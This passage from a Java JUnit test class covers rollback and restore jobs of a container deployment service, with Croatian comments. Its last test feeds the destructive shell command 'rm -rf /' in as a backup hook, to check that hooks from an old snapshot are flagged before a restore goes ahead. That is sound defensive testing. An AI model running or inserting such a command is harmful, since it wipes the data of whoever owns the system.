        assertEquals(head, remote().head(), "nema commita");
    }

    @Test
    void rollbackHandOverWithoutReleasingFirstAndTrailersAdded() {
        FakeLayout layout = new FakeLayout();
        Job.Snapshot job = rollback(new RestoreRollback("t", "alfa: vraćeno", "edge", bytes(COMPOSE),
                Map.of("Spaas-Rollback", "20261110-120000"), layout));

        assertEquals(Job.OK, job.status(), job.log());
        assertTrue(layout.busyAtHandOver, "servis nije bio slobodan prije predaje");
        assertTrue(busy.reason("alfa").isEmpty());
        CommitInfo head = remote().log(1, null).getFirst();
        assertEquals("20261110-120000", head.rollbackTs());
        assertEquals("2026-11-10T12:01:00Z", head.backupTs());
    }

    @Test
    void rollbackLayoutDoneWhenCommitLandedButApplyFailed() {
        FakeLayout layout = new FakeLayout();
        // primjena ChangeServicea ne uspije nakon commita
        edge.when(c -> c.equals(CMD + " up -d --remove-orphans"), () -> new ExecResult(1, "", "docker ne odgovara"));
        String head = store.head();

        Job.Snapshot job = rollback(new RestoreRollback("t", "alfa: vraćeno", "edge", layout));

        assertEquals(Job.FAILED, job.status());
        assertNotEquals(head, remote().head(), "commit postoji");
        assertTrue(layout.calls.contains("done"), layout.calls.toString());
        assertFalse(layout.calls.contains("undo"), "podaci se nakon commita ne vraćaju");
    }

    @Test
    void failedPostHookMarksLayoutDoneOnce() {
        // M1: post hook ne uspije nakon primjene; zamjena direktorija se završava točno jednom
        edge.seed(WORK + "/config/app.yml", RepoYaml.write(specWithHooks()));
        edge.when(c -> c.contains("maintenance-off"), () -> new ExecResult(1, "", "occ: greška"));
        FakeLayout layout = new FakeLayout();

        Job.Snapshot job = rollback(new RestoreRollback("t", "alfa: vraćeno", "edge", layout));

        assertEquals(Job.FAILED, job.status(), job.log());
        assertTrue(job.log().contains("Post hook"), job.log());
        assertEquals(List.of("prepare", "await", "done", "handOver"), layout.calls);
    }

    @Test
    void rollbackRefusedWhenComposeChangedMeanwhile() {
        Job.Snapshot job = rollback(new RestoreRollback("t", "m", "edge", bytes("services: {}\n"), Map.of(), null));

        assertEquals(Job.FAILED, job.status());
        assertTrue(job.log().contains("ROLLBACK_CHANGED"), job.log());
        assertEquals(0, safetyRuns.get());
    }

    @Test
    void rollbackOnBusyServiceIsServiceBusy() {
        busy.claim("alfa", "nadogradnja u tijeku");
        assertThrows(net.slavus.spaas.change.ServiceBusyException.class, () -> service().start("alfa", TS, "all",
                "inplace", null, "alfa", "ana", new RestoreRollback("t", "m", "edge", null)));
        busy.release("alfa");
        assertTrue(nodeOps.busy("edge").isEmpty());
    }

    /** Hook iz stare snimke koji blokira vraćanje: poruka kaže kako dalje (hook najprije u app.yml). */
    @Test
    void snapshotHookProblemSaysHowToProceed() {
        ServiceSpec snap = new ServiceSpec("app", "n", null, null, null, null,
                new ServiceSpec.Backup("files", null, null, null, List.of("rm -rf /"), null), null);
        List<String> p = RestoreService.snapshotHookProblems(snap, null, List.of("app"));
        assertEquals(1, p.size(), p.toString());
        assertTrue(p.get(0).contains("najprije ga dodaj u backup.pre u app.yml"), p.get(0));
    }
}
